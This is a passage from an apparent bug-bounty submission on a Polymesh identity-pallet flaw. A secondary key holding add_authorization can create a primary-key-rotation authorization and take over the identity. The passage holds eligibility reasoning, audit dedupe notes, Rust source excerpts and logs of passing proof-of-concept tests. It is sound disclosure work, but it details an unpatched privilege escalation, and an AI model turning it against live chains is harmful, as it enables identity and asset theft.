associated released binaries, as deployed in the Mainnet runtime." The finding is not in the
out-of-scope list (user-deployed contracts, test code, legacy confidential assets, websites,
third-party/upstream dependencies).

### Is it reproducible in the latest published release?

Yes. The latest published release is `v8.2.1` (commit
`f304ddc9675239deb3c81b5f6f8b98fb9d0260a1`). The vulnerable functions are present there, and
the PoC passes on `v8.2.1`: 11 passed, 0 failed, 686 filtered out. The policy requires
reproducibility in the latest published release; this satisfies it. The same code also exists
on the `develop` commit `5823de6`, where the cold clean-clone build was run.

### What severity could apply?

The policy's illustrative table:

- **CRITICAL:** "takeover of an identity the attacker has no rights to."
- **HIGH:** "bypass of compliance rules, transfer restrictions, or permission checks by an
  attacker holding no relevant permission."

The impact is identity takeover, which is the CRITICAL example. But the attacker holds a
secondary key with `Identity.add_authorization`, so the "no rights" / "no relevant permission"
language is not a clean fit. A defensible position is **High**, with **Critical** arguable if
Polymesh treats a narrow `add_authorization` delegation as giving no rights to the identity.
The program has no fixed severity-to-payout mapping.

### The clause that matters most

The policy says, under "Likelihood and prerequisites":

> "So is a key or agent that already holds some permission on the target exceeding it, unless
> the finding bypasses the underlying authorization completely."

This is the main payability risk. The attacker is a key that already holds
`Identity.add_authorization` and exceeds it. The counter-argument is the exception: the
underlying authorization for key management is **primary-key-only** (`ensure_primary_key` on
the direct extrinsics), and the generic `add_authorization` path bypasses that authorization
completely. The permission held is a generic authorization-creation permission, not
key-management authority. The repository's own invariant says a secondary key must never be
able to escalate its own permissions. On that reading, the finding is a complete bypass of the
primary-key boundary, not a mere "key with some permission doing a slightly larger version of
its job."

The opposite reading is also available to Polymesh: a permissioned secondary key is an
"already-privileged position", and the policy says attacks requiring "other already-privileged
positions" do not qualify. A reviewer could classify this as a privileged-key issue and rate
it lower or decline it. This is the honest risk.

### Other non-qualifying issues to check

- **"Behavior that the documentation or specification describes as intended."** The extrinsic
  table says `add_authorization` is callable by any permissioned key, but the spec's §6
  invariant says a secondary key must never escalate its own permissions. The escalation is
  not described as intended. This is the strongest answer to the "documented behavior"
  objection.
- **"Duplicates, known issues, issues already fixed ... audit reports."** The audit search
  found no match; the SRLabs `add_authorization` item is a weight/DoS issue. The program's own
  duplicate check is authoritative.
- **"Attacks that require control of on-chain governance, a supermajority of validators/
  operators, or other already-privileged positions."** The attacker does not need governance
  or validators; the prerequisite is a delegated secondary key. Whether that is an
  "already-privileged position" is the judgment call above.

### Payout conditions

The Terms allow Polymesh to require identity verification and sanctions screening before a
Bounty Payout, and no payout is made to sanctioned individuals, entities, or residents of
sanctioned countries. The program is discretionary. These conditions are separate from the
technical eligibility of the finding.

### Conclusion

**In scope and eligible to be assessed; potentially payable.** The finding satisfies the
in-scope asset and latest-release reproduction requirements. The likely outcome is a
**High**-severity reward, with **Critical** arguable; the main risk is the policy's "key that
already holds some permission" clause and the "already-privileged position" exclusion. No
payment is guaranteed; Polymesh decides in its sole discretion. Do not claim a specific
amount.

## Duplicate / known-issue check

The `audit/` directory in the repository was searched:

- **Hashlock v8.0.0** (`Polymesh Audit Report - Hashlock v8.0.0.pdf`): finding list
  H-01…H-04, M-01…M-06, L-01…L-11. It covers settlement, staking, asset, STO, relayer, and
  snapshot. It does not list this identity authorization escalation.
- **SRLabs v6** (`Polymesh v6 audit - SR Labs.pdf`): the only `add_authorization` item is a
  weight/DoS issue (inadequate weight for the extrinsic), not a permission escalation.
- **Hacken v7** (`Hacken - Polymesh v7.0.0 Audit.pdf`): covers contracts, staking, and related
  changes; no matching identity authorization finding.
- **Atredis v5** and **Least Authority P-DART**: different scopes; no matching finding.

This is not a guarantee of novelty. The program's own duplicate check is authoritative.

## Disclosure status

Not disclosed. No email, issue, pull request, or bounty submission has been sent. The operator
decides whether and when to submit.

---

# 7. Source references

# POLYMESH-BH-02 — Source references

Latest published release: `v8.2.1`, commit
`f304ddc9675239deb3c81b5f6f8b98fb9d0260a1`. Also present on `develop` commit
`5823de6d7c640934d2a1520144aa414c361a5cc8` (`5823de6`). The code is identical in both;
the line numbers below are from `v8.2.1`.

## 1. The extrinsic

`pallets/identity/src/lib.rs:698-710`:

```rust
// Manage generic authorizations
/// Adds an authorization.
#[pallet::weight(<T as Config>::WeightInfo::add_authorization_full::<T::AccountId>(&data))]
#[pallet::call_index(10)]
pub fn add_authorization(
    origin: OriginFor<T>,
    target: Signatory<T::AccountId>,
    data: AuthorizationData<T::AccountId>,
    expiry: Option<T::Moment>,
) -> DispatchResult {
    Self::base_add_authorization(origin, target, data, expiry)?;
    Ok(())
}
```

## 2. The missing role check

`pallets/identity/src/auth.rs:30-49`:

```rust
pub(crate) fn base_add_authorization(
    origin: T::RuntimeOrigin,
    target: Signatory<T::AccountId>,
    authorization_data: AuthorizationData<T::AccountId>,
    expiry: Option<T::Moment>,
) -> Result<u64, DispatchError> {
    let from_did = Self::ensure_perms(origin)?;
    if let AuthorizationData::JoinIdentity(perms)
    | AuthorizationData::RotatePrimaryKeyToSecondary(perms) = &authorization_data
    {
        Self::ensure_perms_length_limited(perms)?;
    }

    Ok(Self::add_auth(
        from_did,
        target,
        authorization_data,
        expiry,
    )?)
}
```

`ensure_perms` (`pallets/identity/src/keys.rs:736-738`) returns the caller's DID after the
generic call-permission check. It does not require the caller to be the primary key:

```rust
/// Ensure `origin` is signed and permissioned for this call, returning its DID.
pub fn ensure_perms(origin: T::RuntimeOrigin) -> Result<IdentityId, DispatchError> {
    Self::ensure_origin_call_permissions(origin).map(|x| x.primary_did)
}
```

## 3. The authorization records only the DID

`pallets/identity/src/auth.rs:69-78`:

```rust
let auth = Authorization {
    authorization_data: authorization_data.clone(),
    authorized_by: from,
    expiry,
    auth_id: new_auth_id,
    count: T::MaxAuthRetries::get() as u32,
};

Authorizations::<T>::insert(target.clone(), new_auth_id, auth);
AuthorizationsGiven::<T>::insert(from, new_auth_id, target.clone());
```

`authorized_by` is the DID, so the acceptance path cannot distinguish a primary-key issuer
from a secondary-key issuer.

## 4. The acceptance path

`pallets/identity/src/keys.rs:364-379`:

```rust
pub(crate) fn base_rotate_primary_key_to_secondary(
    origin: T::RuntimeOrigin,
    rotation_auth_id: u64,
) -> DispatchResult {
    let new_primary_key = ensure_signed(origin)?;
    let new_primary_key_signer = Signatory::Account(new_primary_key.clone());
    Self::accept_auth_with(
        &new_primary_key_signer,
        rotation_auth_id,
        |data, target_did| {
            let perms = extract_auth!(data, RotatePrimaryKeyToSecondary(p));

            Self::common_rotate_primary_key(target_did, new_primary_key, Some(perms))
        },
    )
}
```

`pallets/identity/src/keys.rs:296-330` (abridged):

```rust
pub fn common_rotate_primary_key(
    target_did: IdentityId,
    new_primary_key: T::AccountId,
    new_permissions: Option<Permissions>,
) -> DispatchResult {
    let old_primary_key =
        Self::get_primary_key(target_did).ok_or(Error::<T>::InvalidAccountKey)?;

    // ... checks that the new key is unlinked or a secondary key of target_did ...

    if new_permissions.is_none() {
        Self::ensure_key_unlinkable_from_did(&old_primary_key)?;
    }

    // Replace primary key of the owner that initiated key rotation.
    let key_record = KeyRecord::PrimaryKey(target_did);
    // ... writes the new primary key and optionally the old key as a secondary ...
}
```

## 5. The intended primary-only boundary

`pallets/identity/src/lib.rs` and `keys.rs` use `ensure_primary_key` for the direct
key-management extrinsics:

- `add_secondary_keys_with_authorization` (`lib.rs:792` → `keys.rs:445`)
- `set_secondary_key_permissions` (`lib.rs:806` → `keys.rs:383`)
- `remove_secondary_keys` (`lib.rs:822` → `keys.rs:410`)
- `freeze_secondary_keys` / `unfreeze_secondary_keys` (`lib.rs:683/690` → `keys.rs:570`)

`ensure_primary_key` (`keys.rs:691-703`):

```rust
pub fn ensure_primary_key(
    origin: T::RuntimeOrigin,
) -> Result<(T::AccountId, IdentityId), DispatchError> {
    let sender = ensure_signed(origin)?;
    let key_rec = KeyRecords::<T>::get(&sender)
        .ok_or(pallet_permissions::Error::<T>::UnauthorizedCaller)?;
    let did = key_rec.is_primary_key().ok_or(Error::<T>::KeyNotAllowed)?;
    ensure!(
        !Self::is_did_locked(did),
        Error::<T>::UnauthorizedCallerDidInactive
    );
    Ok((sender, did))
}
```

The authorization path does not use this check for `JoinIdentity`/`RotatePrimaryKey*`.

## 6. The specification's invariant

`docs/spec/02-permissions.md`, §6:

> "When adding a new 'identity administration' extrinsic, decide explicitly whether secondary
> keys may call it; default to primary-only for anything that changes the key set or
> permissions (a secondary key must never be able to escalate its own permissions)."

`docs/spec/02-permissions.md`, §9 checklist:

> "- [ ] No path grants a secondary key the ability to modify its own or others' permissions."

`docs/spec/01-identity-keys.md` extrinsic table:

> "| `add_authorization(10)` | any permissioned key of issuer DID | create an authorization |"

The table documents the callable-by-any-permissioned-key behavior; the invariant requires that
this not become a permission escalation. The code enforces the invariant for the direct
key-management extrinsics but not for the authorization payloads.

## 7. The pre-existing test that proves the intended boundary

`pallets/runtime/tests/src/identity_test.rs:231-264`:

```rust
fn only_primary_key_can_add_secondary_key_permissions_with_externalities() {
    let alice = User::new(Sr25519Keyring::Alice);
    let bob = User::new_with(alice.did, Sr25519Keyring::Bob);
    let charlie = User::new_with(alice.did, Sr25519Keyring::Charlie);

    add_secondary_key(alice.did, charlie.acc());
    add_secondary_key(alice.did, bob.acc());

    let set = |by: User, to: User, perms| {
        Identity::set_secondary_key_permissions(by.origin(), to.acc(), perms)
    };

    assert_ok!(set(alice, bob, Permissions::empty()));
    assert_ok!(set(alice, charlie, Permissions::empty()));

    // Bob tries to get better permission by himself at `alice` Identity.
    assert_noop!(set(bob, bob, Permissions::default()), Error::KeyNotAllowed);
    ...
}
```

Bob cannot change permissions through the direct path, but BH-02 shows he can rotate the
primary key through `add_authorization` when he holds that one permission.

---

# 8. Audit dedupe

# POLYMESH-BH-02 — Audit dedupe notes

## Method

The `audit/` directory of the `polymesh-node` checkout contains seven PDF reports. `pdftotext`
was not installed; the reports were text-extracted with `pypdf` and searched for:

```
add_authorization | RotatePrimaryKey | rotate primary | secondary key |
permission escalation | privilege escalation
```

The finding titles in the Hashlock v8.0.0 report were also listed explicitly.

## Results

### Hashlock v8.0.0

Finding list extracted from the report:

```
[H-01] Settlement Proof Replay Overwrites Active Settlements
[H-02] Venue Filtering Bypass via Empty venue_id in Settlement Instructions
[H-03] Existing Validators Can Bypass ValidatorCommissionCap and Inflate Commission
[H-04] Infinite BalanceOf Inflation via Same-Identity Transfers
[M-01] Self-Transfer Removes Owner from Agents: Permanent Asset Orphaning
[M-02] Unauthorized Cancellation of Scheduled SettleOnAffirmation Execution
[M-03] Source DID Spoofing in NFT controller_transfer
[M-04] Mediator Can Withdraw Affirmation From Locked Instructions
[M-05] Subsidiser's Locked Tx Fee Burned When Protocol Fees Exhaust
[M-06] Failed issuer-paid authorization retries can charge the issuer
[L-01] No Safety Bounds on Lock Extension
[L-02] Unbounded NFT Migration Re-Executes on Every Runtime Upgrade
[L-03] Missing Cleanup of LockedTimestamp
[L-04] Revoked STO Creators Can Still Reconfigure or Terminate Fundraisers
[L-05] Duplicate signer inputs bypass venue signer limit
[L-06] Unbounded Weight Calculation in snapshot
[L-07] Any malicious user can prevent other user's SettleOnBlock instructions
[L-08] SettleAfterLock Instructions Can Be Created Without Mediators
[L-09] key_hasher charges twox_128 and twox_256 at the twox_64 rate
[L-10] Release Coordinator Can Indefinitely Delay Approved RC-Replacement
[L-11] Weight Underestimation and Nested Loop [O(N * M)]
```

No identity `add_authorization` privilege escalation.

### SRLabs v6

The report's `add_authorization` mention is a **weight/DoS** issue: the weight benchmark for
`add_authorization` did not account for the worst case. It is not a permission or role check.

### Hacken v7

The report covers the v6→v7 changes (asset identifiers, staking, contracts). The identity
authorization escalation is not listed.

### Atredis v5 / Least Authority P-DART

Different scopes (feature review / P-DART). No matching finding.

## Caveat

This is a best-effort search of the reports shipped in the repository. It is not a guarantee
that the issue is novel. The bounty program's own duplicate check is authoritative.

---

# 9. Fresh reproduction evidence

POLYMESH-BH-02 — fresh reproduction on a clean clone
=====================================================

Source:     PolymeshAssociation/Polymesh
Commit:     5823de6d7c640934d2a1520144aa414c361a5cc8 (5823de6, develop)
Clone:      fresh `git init` + `git fetch --depth=1 origin <commit>` (148 MB)
Host:       Docker `rust:latest` (Debian trixie), 4 vCPU, 15 GiB RAM
Toolchain:  nightly-2026-09-01 (1.100.0-nightly, 0dfb098f3 2026-08-31),
            auto-installed by rustup from rust-toolchain.toml
Patch:      git apply /bh02/SUBMISSION/03_poc_tests.patch
Command:    SKIP_WASM_BUILD=1 CARGO_TARGET_DIR=/target \
            cargo test -p polymesh-runtime-tests --locked --lib -- \
            secondary_key_ --nocapture
Exit code:  0

------------------------------------------------------------
Output
------------------------------------------------------------

   Compiling polymesh-runtime-tests v1.0.0 (/work/pallets/runtime/tests)
    Finished `test` profile [unoptimized + debuginfo] target(s) in 8m 22s
     Running unittests src/lib.rs (/target/debug/build/polymesh-runtime-tests/b94b11f15e072cc8/out/polymesh_runtime_tests-b94b11f15e072cc8)

running 11 tests
test identity_test::secondary_key_can_rotate_primary_key ... ok
test identity_test::secondary_key_can_grant_full_permissions ... ok
test identity_test::only_primary_key_can_add_secondary_key_permissions ... ok
test asset_test::secondary_key_not_authorized_for_asset_test ... ok
test multisig::multisig_as_secondary_key_default_perms ... ok
test identity_test::set_secondary_key_permissions_with_bad_perms ... ok
test identity_test::secondary_key_with_bad_permissions ... ok
test portfolio::restricted_secondary_key_cannot_quit_unscoped_portfolio_custody ... ok
test staking_extra_tests::remove_permissioned_validator_chills_frozen_secondary_key_stashes ... ok
test settlement_pallet::transfer_funds::reject_secondary_key_transfer_without_permission ... ok
test settlement_pallet::transfer_funds::same_identity_transfer_rejects_receiver_portfolio_without_secondary_key_permission ... ok

test result: ok. 11 passed; 0 failed; 0 ignored; 0 measured; 686 filtered out; finished in 0.04s

------------------------------------------------------------
Notes
------------------------------------------------------------

- The two BH-02 tests are the first two lines of the run.
- `only_primary_key_can_add_secondary_key_permissions` is pre-existing and passes in the
  same run: the direct key-management path is primary-only, which is the boundary the
  authorization path bypasses.
- The build was a cold build into an empty /target (8m 22s); the test run itself took 0.04s.
- No live network, node, or credentials were used for the test. The container used the
  public crates.io and GitHub dependencies only to compile.

---

# 10. Latest release evidence (v8.2.1)

POLYMESH-BH-02 — reproduction against the latest published release (v8.2.1)
==========================================================================

Tag:        v8.2.1
Commit:     f304ddc9675239deb3c81b5f6f8b98fb9d0260a1
Source:     PolymeshAssociation/Polymesh
Worktree:   fresh `git worktree add --detach /workspace/polymesh-v821 v8.2.1`
Patch:      git apply .../03_poc_tests.patch (111 insertions, clean)
Host:       Docker, Debian trixie, 4 vCPU, 15 GiB RAM
Toolchain:  nightly-2026-09-01 (1.100.0-nightly, 0dfb098f3 2026-08-31)
Command:    SKIP_WASM_BUILD=1 CARGO_TARGET_DIR=/target \
            cargo test -p polymesh-runtime-tests --locked --lib -- \
            secondary_key_ --nocapture
Exit code:  0

The target directory was reused from the earlier clean-clone build, so this
rebuild took 1m 34s. The earlier clean-clone cold build took 8m 22s.

------------------------------------------------------------
Output
------------------------------------------------------------

    Finished `test` profile [unoptimized + debuginfo] target(s) in 1m 34s
     Running unittests src/lib.rs (/target/debug/build/polymesh-runtime-tests/b94b11f15e072cc8/out/polymesh_runtime_tests-b94b11f15e072cc8)

running 11 tests
test identity_test::secondary_key_can_rotate_primary_key ... ok
test identity_test::secondary_key_can_grant_full_permissions ... ok
test identity_test::only_primary_key_can_add_secondary_key_permissions ... ok
test asset_test::secondary_key_not_authorized_for_asset_test ... ok
test multisig::multisig_as_secondary_key_default_perms ... ok
test identity_test::secondary_key_with_bad_permissions ... ok
test portfolio::restricted_secondary_key_cannot_quit_unscoped_portfolio_custody ... ok
test identity_test::set_secondary_key_permissions_with_bad_perms ... ok
test settlement_pallet::transfer_funds::reject_secondary_key_transfer_without_permission ... ok
test staking_extra_tests::remove_permissioned_validator_chills_frozen_secondary_key_stashes ... ok
test settlement_pallet::transfer_funds::same_identity_transfer_rejects_receiver_portfolio_without_secondary_key_permission ... ok

test result: ok. 11 passed; 0 failed; 0 ignored; 0 measured; 686 filtered out; finished in 0.04s

------------------------------------------------------------
Source check
------------------------------------------------------------

`pallets/identity/src/auth.rs` at v8.2.1 contains the same `base_add_authorization`:

    let from_did = Self::ensure_perms(origin)?;
    if let AuthorizationData::JoinIdentity(perms)
    | AuthorizationData::RotatePrimaryKeyToSecondary(perms) = &authorization_data
    {
        Self::ensure_perms_length_limited(perms)?;
    }
    Ok(Self::add_auth(from_did, target, authorization_data, expiry)?)

`pallets/identity/src/keys.rs` at v8.2.1 contains the same
`base_rotate_primary_key_to_secondary` and `common_rotate_primary_key`.
